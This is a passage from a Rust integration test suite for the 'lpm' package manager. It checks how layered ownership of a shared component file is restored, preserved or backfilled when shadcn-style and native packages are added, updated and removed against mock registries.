    // -> C(Z, L=2) + D(Z, L=2)) where both C and D drop while B stays (shadowed,
    // skips in Pass 1) and A is out-of-graph; dry-run must predict restore and
    // real delivery must restore X (ignoring out-of-graph lower owner A).
    *b_files.lock().unwrap() =
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]);
    *c_files.lock().unwrap() =
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Z\n" }]);
    *d_files.lock().unwrap() =
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Z\n" }]);
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p2)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2)
        .args(["add", "@t/b", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&p2)
        .args([
            "add",
            "@t/c",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2)
        .args(["add", "@t/d", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    *c_files.lock().unwrap() =
        json!([{ "path": "ui/c-only.tsx", "type": "registry:ui", "content": "// C\n" }]);
    *d_files.lock().unwrap() =
        json!([{ "path": "ui/d-only.tsx", "type": "registry:ui", "content": "// D\n" }]);

    // Update B (L=1, shadowed so skips in Pass 1) + C + D (L=2, both dropping)
    // while A (L=1) is out-of-graph!
    let dry2 = lpm(&p2)
        .args([
            "add",
            "@t/b",
            "@t/c",
            "@t/d",
            "--dry-run",
            "--json",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(dry2.status.success());
    let dry2_json: serde_json::Value = serde_json::from_slice(&dry2.stdout).unwrap();
    let has_restore = dry2_json["items"].as_array().unwrap().iter().any(|pkg| {
        pkg.get("stale_files")
            .and_then(|s| s.as_array())
            .is_some_and(|arr| arr.iter().any(|f| f["action"] == "restore"))
    });
    assert!(
        has_restore,
        "dry-run must predict restore when co-owned top layer drops over out-of-graph lower owner: {dry2_json}"
    );
    lpm(&p2)
        .args([
            "add",
            "@t/b",
            "@t/c",
            "@t/d",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        p2.read_file("src/components/ui/shared.tsx"),
        "// X\n",
        "dropping co-owned top layer must restore out-of-graph lower owner A's bytes X"
    );
    for pkg in ["@t/b", "@t/c", "@t/d", "@t/a"] {
        lpm(&p2).args(["remove", pkg]).assert().success();
    }
    assert_eq!(p2.read_file("src/components/ui/shared.tsx"), "// U\n");
    assert!(!p2.file_exists("lpm-sources.json"));
}

#[tokio::test]
async fn case_aliased_stale_drops_preserve_out_of_graph_alias_and_reduce_batch_aliases() {
    let probe = TempProject::empty(r#"{"name":"probe","version":"1.0.0"}"#);
    probe.write_file("probe.txt", "1");
    if !probe.path().join("PROBE.TXT").exists() {
        // Case-sensitive filesystem: `shared.tsx` and `Shared.tsx` are distinct files.
        return;
    }

    let shadcn_server = MockServer::start().await;
    let a_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]),
    ));
    let b_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/Shared.tsx", "type": "registry:ui", "content": "// Y\n" }]),
    ));
    for (name, store) in [("a", a_files.clone()), ("b", b_files.clone())] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{name}.json")))
            .respond_with(move |_req: &wiremock::Request| {
                ResponseTemplate::new(200).set_body_json(json!({
                    "name": name,
                    "type": "registry:ui",
                    "files": *store.lock().unwrap()
                }))
            })
            .mount(&shadcn_server)
            .await;
    }

    // Part A: Out-of-graph case-alias owner `@t/b` (`Shared.tsx`) must prevent
    // `@t/a` (`shared.tsx`) stale drop from deleting the shared file.
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    *b_files.lock().unwrap() =
        json!([{ "path": "ui/Shared.tsx", "type": "registry:ui", "content": "// X\n" }]);
    lpm(&p1)
        .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&p1)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    *a_files.lock().unwrap() =
        json!([{ "path": "ui/a-only.tsx", "type": "registry:ui", "content": "// A\n" }]);

    let dry = lpm(&p1)
        .args([
            "add",
            "@t/a",
            "--dry-run",
            "--json",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(dry.status.success());
    let dry_json: serde_json::Value = serde_json::from_slice(&dry.stdout).unwrap();
    assert_eq!(
        dry_json["stale_files"][0]["action"], "preserve",
        "dry-run must recognize out-of-graph case-alias owner: {dry_json}"
    );
    lpm(&p1)
        .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert!(
        p1.file_exists("src/components/ui/shared.tsx"),
        "stale drop must preserve file owned under case alias by @t/b"
    );

    // Part B: Batch stale drop of `shared.tsx` (a, L=1, Overwrite(X, U)) and
    // `Shared.tsx` (b, L=2, Overwrite(Y, X)) must reduce across case aliases and restore U.
    *a_files.lock().unwrap() =
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]);
    *b_files.lock().unwrap() =
        json!([{ "path": "ui/Shared.tsx", "type": "registry:ui", "content": "// Y\n" }]);
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p2)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    *a_files.lock().unwrap() =
        json!([{ "path": "ui/a-only.tsx", "type": "registry:ui", "content": "// A\n" }]);
    *b_files.lock().unwrap() =
        json!([{ "path": "ui/b-only.tsx", "type": "registry:ui", "content": "// B\n" }]);

    lpm(&p2)
        .args([
            "add",
            "@t/a",
            "@t/b",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        p2.read_file("src/components/ui/shared.tsx"),
        "// U\n",
        "batch stale drop across case aliases must reduce layers and restore original U"
    );
}

#[tokio::test]
async fn cascade_remove_coalesces_deleted_to_restore_and_keeps_originals_elsewhere() {
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/parent.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "parent",
            "type": "registry:ui",
            "registryDependencies": ["@t/a", "@t/b"],
            "files": [{ "path": "ui/parent.tsx", "type": "registry:ui", "content": "// P\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/a.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "a",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/b.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "b",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Y\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // Part A: `PendingDiskFileState::Deleted { removal_index }` transitions cleanly
    // to `Restore` when cascading a top `Create` layer (after user deleted disk)
    // into a lower `Overwrite` layer with a local backup of U.
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p1.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p1)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    // User deletes shared.tsx, then @t/b creates it at L=2 (Create).
    std::fs::remove_file(p1.path().join("src/components/ui/shared.tsx")).unwrap();
    lpm(&p1)
        .args(["add", "@t/b", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    // Chain @t/parent -> @t/b (L=2, Create) -> @t/a (L=1, Overwrite(X, U))
    // so the cascade removes @t/b FIRST (emitting Delete -> PendingDiskFileState::Deleted)
    // and then @t/a SECOND (coalescing Deleted -> Restore U in place).
    let mut state: serde_json::Value =
        serde_json::from_str(&p1.read_file("lpm-sources.json")).unwrap();
    state["packages"]["@t/b"]["transitive"] = json!(true);
    state["packages"]["@t/b"]["requiredBy"] = json!(["@t/parent"]);
    state["packages"]["@t/a"]["transitive"] = json!(true);
    state["packages"]["@t/a"]["requiredBy"] = json!(["@t/b"]);
    state["packages"]["@t/parent"] = json!({
        "version": "1",
        "files": {},
        "source": {
            "kind": "shadcn",
            "url": format!("{}/r/parent.json", shadcn_server.uri()),
            "itemDigest": "sha256-p",
            "itemName": "parent"
        }
    });
    p1.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&state).unwrap(),
    );
    // Remove @t/parent -> cascades @t/a (L=1) and @t/b (L=2): even when @t/b
    // deletes first and @t/a restores U next, the cascade coalesces to ONE Restore.
    lpm(&p1).args(["remove", "@t/parent"]).assert().success();
    assert_eq!(p1.read_file("src/components/ui/shared.tsx"), "// U\n");
    assert!(!p1.file_exists("lpm-sources.json"));

    // Part B: Upper `Here` backup restores into lower `Elsewhere` backup during
    // cascade — JSON output must preserve `originals_elsewhere` notice!
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p2)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    // Simulate teammate checkout where @t/a's backup is Elsewhere before @t/b overwrites locally.
    std::fs::remove_dir_all(p2.path().join(".lpm/added-source-backups")).unwrap();
    lpm(&p2)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let mut state2: serde_json::Value =
        serde_json::from_str(&p2.read_file("lpm-sources.json")).unwrap();
    // Make @t/parent require @t/b first and @t/a second via key ordering (z_parent -> @t/b -> @t/a).
    state2["packages"]["@t/b"]["transitive"] = json!(true);
    state2["packages"]["@t/b"]["requiredBy"] = json!(["@t/parent"]);
    state2["packages"]["@t/a"]["transitive"] = json!(true);
    state2["packages"]["@t/a"]["requiredBy"] = json!(["@t/b"]);
    state2["packages"]["@t/parent"] = json!({
        "version": "1",
        "files": {},
        "source": {
            "kind": "shadcn",
            "url": format!("{}/r/parent.json", shadcn_server.uri()),
            "itemDigest": "sha256-p",
            "itemName": "parent"
        }
    });
    p2.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&state2).unwrap(),
    );
    let out = lpm(&p2)
        .args(["remove", "@t/parent", "--json"])
        .output()
        .unwrap();
    assert!(out.status.success());
    let json_out: serde_json::Value = serde_json::from_slice(&out.stdout).unwrap();
    let elsewhere = json_out["originalsElsewhere"]
        .as_array()
        .cloned()
        .unwrap_or_default();
    assert!(
        elsewhere
            .iter()
            .any(|v| v.as_str() == Some("src/components/ui/shared.tsx")),
        "cascade restoring upper Here into lower Elsewhere must keep originals_elsewhere: {json_out}"
    );
    assert_eq!(p2.read_file("src/components/ui/shared.tsx"), "// X\n");
}

#[tokio::test]
async fn backfill_layers_groups_pre_v4_co_owners_and_orders_manual_edit_and_mixed_chains() {
    use sha2::{Digest as _, Sha256};

    let sha_digest = |bytes: &[u8]| format!("sha256-{}", hex::encode(Sha256::digest(bytes)));
    let backup_rel = |pkg: &str, path: &str| {
        let mut hasher = Sha256::new();
        hasher.update(pkg.as_bytes());
        hasher.update([0]);
        hasher.update(path.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(hasher.finalize())
        )
    };
    let shadcn_server = MockServer::start().await;
    for (name, content) in [("a", "// U\n"), ("z", "// U\n"), ("extra", "// W\n")] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{name}.json")))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": name,
                "type": "registry:ui",
                "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": content }]
            })))
            .mount(&shadcn_server)
            .await;
    }

    let u_d = sha_digest(b"// U\n");
    let x_d = sha_digest(b"// X\n");
    let e_d = sha_digest(b"// E\n");
    let y_d = sha_digest(b"// Y\n");

    // Part A: Pre-v4 same-layer co-owners (`z = Overwrite(U, bak=U)` + `a = Create(U)`,
    // neither having `layer`). Re-adding `@t/z` must backfill BOTH to layer 1 so
    // removing `@t/a` then `@t/z` restores U instead of deleting it!
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p1.write_file("src/components/ui/shared.tsx", "// U\n");
    p1.write_file(
        &backup_rel("@t/z", "src/components/ui/shared.tsx"),
        "// U\n",
    );
    p1.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&json!({
            "schemaVersion": 4,
            "packages": {
                "@t/a": {
                    "version": "1",
                    "files": {
                        "src/components/ui/shared.tsx": {
                            "source": "ui/shared.tsx",
                            "digest": u_d,
                            "action": "create"
                        }
                    },
                    "source": { "kind": "shadcn", "url": format!("{}/r/a.json", shadcn_server.uri()), "itemDigest": "sha256-a", "itemName": "a" }
                },
                "@t/z": {
                    "version": "1",
                    "files": {
                        "src/components/ui/shared.tsx": {
                            "source": "ui/shared.tsx",
                            "digest": u_d,
                            "action": "overwrite",
                            "originalDigest": u_d
                        }
                    },
                    "source": { "kind": "shadcn", "url": format!("{}/r/z.json", shadcn_server.uri()), "itemDigest": "sha256-z", "itemName": "z" }
                }
            }
        }))
        .unwrap(),
    );
    lpm(&p1)
        .args(["add", "@t/z", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    let st1: serde_json::Value = serde_json::from_str(&p1.read_file("lpm-sources.json")).unwrap();
    assert_eq!(
        st1["packages"]["@t/a"]["files"]["src/components/ui/shared.tsx"]["layer"],
        st1["packages"]["@t/z"]["files"]["src/components/ui/shared.tsx"]["layer"],
        "pre-v4 Create co-owner and Overwrite must share the same backfilled layer: {st1}"
    );
    lpm(&p1).args(["remove", "@t/a"]).assert().success();
    lpm(&p1).args(["remove", "@t/z"]).assert().success();
    assert_eq!(p1.read_file("src/components/ui/shared.tsx"), "// U\n");
    assert!(!p1.file_exists("lpm-sources.json"));

    // Part B: Manual-edit-separated chains (`z = Create(X)` then user edit `E` then
    // `a = Overwrite(Y, bak=E)` with live disk `Y`, no layers): backfill must put
    // live `a` on top (layer 2) above `z` (layer 1).
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/shared.tsx", "// Y\n");
    p2.write_file(
        &backup_rel("@t/a", "src/components/ui/shared.tsx"),
        "// E\n",
    );
    p2.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&json!({
            "schemaVersion": 4,
            "packages": {
                "@t/a": {
                    "version": "1",
                    "files": {
                        "src/components/ui/shared.tsx": {
                            "source": "ui/shared.tsx",
                            "digest": y_d,
                            "action": "overwrite",
                            "originalDigest": e_d
                        }
                    },
                    "source": { "kind": "shadcn", "url": format!("{}/r/a.json", shadcn_server.uri()), "itemDigest": "sha256-a", "itemName": "a" }
                },
                "@t/z": {
                    "version": "1",
                    "files": {
                        "src/components/ui/shared.tsx": {
                            "source": "ui/shared.tsx",
                            "digest": x_d,
                            "action": "create"
                        }
                    },
                    "source": { "kind": "shadcn", "url": format!("{}/r/z.json", shadcn_server.uri()), "itemDigest": "sha256-z", "itemName": "z" }
                }
            }
        }))
        .unwrap(),
    );
    lpm(&p2)
        .args([
            "add",
            "@t/extra",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let st2: serde_json::Value = serde_json::from_str(&p2.read_file("lpm-sources.json")).unwrap();
    let z_l = st2["packages"]["@t/z"]["files"]["src/components/ui/shared.tsx"]["layer"]
        .as_u64()
        .unwrap();
    let a_l = st2["packages"]["@t/a"]["files"]["src/components/ui/shared.tsx"]["layer"]
        .as_u64()
        .unwrap();
    assert!(
        z_l < a_l,
        "live on-disk chain (@t/a) must backfill above buried chain (@t/z): z={z_l}, a={a_l}"
    );

    // Part C: Mixed unlayered `z = Create(X)` below already-layered `a = Overwrite(Y, bak=X, layer=1)`.
    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p3,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p3.write_file("src/components/ui/shared.tsx", "// Y\n");
    p3.write_file(
        &backup_rel("@t/a", "src/components/ui/shared.tsx"),
        "// X\n",
    );
    p3.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&json!({
            "schemaVersion": 4,
            "packages": {
                "@t/a": {
                    "version": "1",
                    "files": {
                        "src/components/ui/shared.tsx": {
                            "source": "ui/shared.tsx",
                            "digest": y_d,
                            "action": "overwrite",
                            "originalDigest": x_d,
                            "layer": 1
                        }
                    },
                    "source": { "kind": "shadcn", "url": format!("{}/r/a.json", shadcn_server.uri()), "itemDigest": "sha256-a", "itemName": "a" }
                },
                "@t/z": {
                    "version": "1",
                    "files": {
                        "src/components/ui/shared.tsx": {
                            "source": "ui/shared.tsx",
                            "digest": x_d,
                            "action": "create"
                        }
                    }
                }
            }
        }))
        .unwrap(),
    );
    lpm(&p3)
        .args([
            "add",
            "@t/extra",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let st3: serde_json::Value = serde_json::from_str(&p3.read_file("lpm-sources.json")).unwrap();
    let z3 = st3["packages"]["@t/z"]["files"]["src/components/ui/shared.tsx"]["layer"]
        .as_u64()
        .unwrap();
    let a3 = st3["packages"]["@t/a"]["files"]["src/components/ui/shared.tsx"]["layer"]
        .as_u64()
        .unwrap();
    assert!(
        z3 < a3,
        "unlayered predecessor (@t/z) must re-layer below its layered successor (@t/a): z={z3}, a={a3}"
    );

    // Part D: `u64::MAX` layer counter rejects overflow cleanly instead of colliding.
    let p4 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p4,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p4.write_file("src/components/ui/shared.tsx", "// X\n");
    p4.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&json!({
            "schemaVersion": 4,
            "packages": {
                "@t/a": {
                    "version": "1",
                    "files": {
                        "src/components/ui/shared.tsx": {
                            "source": "ui/shared.tsx",
                            "digest": x_d,
                            "action": "create",
                            "layer": u64::MAX
                        }
                    },
                    "source": { "kind": "shadcn", "url": format!("{}/r/a.json", shadcn_server.uri()), "itemDigest": "sha256-a", "itemName": "a" }
                }
            }
        }))
        .unwrap(),
    );
    let overflow = lpm(&p4)
        .args([
            "add",
            "@t/extra",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!overflow.status.success());
    assert!(
        String::from_utf8_lossy(&overflow.stderr).contains("layer counter overflow"),
        "u64::MAX layer must fail closed with overflow error; stderr={}",
        String::from_utf8_lossy(&overflow.stderr)
    );
}

#[tokio::test]
async fn recreating_deleted_file_and_relinking_over_create_layer_preserve_stack_order() {
    let shadcn_server = MockServer::start().await;
    let a_content = std::sync::Arc::new(std::sync::Mutex::new("// X\n".to_string()));
    let ac = a_content.clone();
    Mock::given(method("GET"))
        .and(path("/r/a.json"))
        .respond_with(move |_req: &wiremock::Request| {
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "a",
                "type": "registry:ui",
                "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": *ac.lock().unwrap() }]
            }))
        })
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/b.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "b",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Y\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // Part A: a creates (L=1) -> user deletes disk -> b creates (must get L=2, not L=1!)
    // -> a --force (Z) relinks over Create layer b to L=3 -> remove a restores Y -> remove b deletes Y.
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p1)
        .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    std::fs::remove_file(p1.path().join("src/components/ui/shared.tsx")).unwrap();
    lpm(&p1)
        .args(["add", "@t/b", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    let st_mid: serde_json::Value =
        serde_json::from_str(&p1.read_file("lpm-sources.json")).unwrap();
    assert_eq!(
        st_mid["packages"]["@t/b"]["files"]["src/components/ui/shared.tsx"]["layer"],
        json!(2),
        "recreating a deleted tracked file must receive max_layer + 1 (layer 2): {st_mid}"
    );
    *a_content.lock().unwrap() = "// Z\n".to_string();
    lpm(&p1)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p1).args(["remove", "@t/a"]).assert().success();
    assert_eq!(
        p1.read_file("src/components/ui/shared.tsx"),
        "// Y\n",
        "removing relinked @t/a must restore @t/b's Y"
    );
    lpm(&p1).args(["remove", "@t/b"]).assert().success();
    assert!(!p1.file_exists("src/components/ui/shared.tsx"));
    assert!(!p1.file_exists("lpm-sources.json"));

    // Part B: remove Case C retires top-layer Overwrite when user reverted disk
    // to immediate lower layer's bytes (U -> a(X, L=1) -> b(Y, L=2), disk reverted to X).
    *a_content.lock().unwrap() = "// X\n".to_string();
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p2)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    p2.write_file("src/components/ui/shared.tsx", "// X\n");
    lpm(&p2).args(["remove", "@t/b"]).assert().success();
    let st_after_b: serde_json::Value =
        serde_json::from_str(&p2.read_file("lpm-sources.json")).unwrap();
    assert!(
        st_after_b["packages"].get("@t/b").is_none(),
        "@t/b must retire cleanly when disk already matches immediate lower layer @t/a: {st_after_b}"
    );
    lpm(&p2).args(["remove", "@t/a"]).assert().success();
    assert_eq!(p2.read_file("src/components/ui/shared.tsx"), "// U\n");
    assert!(!p2.file_exists("lpm-sources.json"));
}

#[tokio::test]
async fn native_and_shadcn_interop_unwinds_shadowed_native_readd_and_strips_solo_layers() {
    let lpm_mock = MockRegistry::start().await;
    let package = "native-shared-pkg";
    let tgz = crate::support::mock_registry::make_tarball_with_files(
        package,
        "1.0.0",
        &[
            (
                "lpm.config.json",
                br#"{"ecosystem":"js","files":[{"src":"shared.tsx"}]}"#,
            ),
            ("shared.tsx", b"// NATIVE-X\n"),
        ],
    );
    lpm_mock.with_package(package, "1.0.0", &tgz).await;

    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/b.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "b",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// SHADCN-Y\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // Part A: Native L=1 -> shadcn L=2 -> native --force unwinds L=1 and backs
    // up shadcn's Y at L=3; removing native restores Y instead of deleting it!
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    crate::support::lpm_with_registry(&p1, &lpm_mock.url())
        .args([
            "add",
            package,
            "--path",
            "src/components/ui",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p1)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    crate::support::lpm_with_registry(&p1, &lpm_mock.url())
        .args([
            "add",
            package,
            "--path",
            "src/components/ui",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p1).args(["remove", package]).assert().success();
    assert_eq!(
        p1.read_file("src/components/ui/shared.tsx"),
        "// SHADCN-Y\n",
        "removing force-re-added native package must restore @t/b's Y instead of deleting it"
    );
    lpm(&p1).args(["remove", "@t/b"]).assert().success();
    assert!(!p1.file_exists("src/components/ui/shared.tsx"));
    assert!(!p1.file_exists("lpm-sources.json"));

    // Part B: Removing shadcn leaves solo native package -> strips redundant
    // `layer` and returns lpm-sources.json from schemaVersion 4 to pre-v4!
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    crate::support::lpm_with_registry(&p2, &lpm_mock.url())
        .args([
            "add",
            package,
            "--path",
            "src/components/ui",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2).args(["remove", "@t/b"]).assert().success();
    let st2: serde_json::Value = serde_json::from_str(&p2.read_file("lpm-sources.json")).unwrap();
    assert!(
        st2["schemaVersion"].as_u64().unwrap() < 4,
        "solo native state after removing shadcn should drop back below schemaVersion 4: {st2}"
    );
    assert!(
        st2["packages"][package]["files"]["src/components/ui/shared.tsx"]
            .get("layer")
            .is_none(),
        "solo native file should have redundant layer stripped: {st2}"
    );
}

#[tokio::test]
async fn teammate_elsewhere_checkout_preserves_same_digest_local_backup_and_allows_add_updates() {
    let shadcn_server = MockServer::start().await;
    let a_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// U\n" }]),
    ));
    let b_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]),
    ));
    for (name, store) in [("a", a_files.clone()), ("b", b_files.clone())] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{name}.json")))
            .respond_with(move |_req: &wiremock::Request| {
                ResponseTemplate::new(200).set_body_json(json!({
                    "name": name,
                    "type": "registry:ui",
                    "files": *store.lock().unwrap()
                }))
            })
            .mount(&shadcn_server)
            .await;
    }

    // Part A: U -> a(U, bak=U, Elsewhere) -> b(X, bak=U, Here).
    // Removing `a` must NOT delete `b`'s verified local backup of U!
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p1.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p1)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    std::fs::remove_dir_all(p1.path().join(".lpm/added-source-backups")).unwrap();
    lpm(&p1)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p1).args(["remove", "@t/a"]).assert().success();
    lpm(&p1).args(["remove", "@t/b"]).assert().success();
    assert_eq!(
        p1.read_file("src/components/ui/shared.tsx"),
        "// U\n",
        "removing lower Elsewhere layer must preserve upper layer's verified same-digest local backup"
    );
    assert!(!p1.file_exists("lpm-sources.json"));

    // Part B: Teammate checkout missing `.lpm/added-source-backups/` must allow
    // no-op re-add, in-place update, and stale drop (preserving disk + matching dry-run).
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p2)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
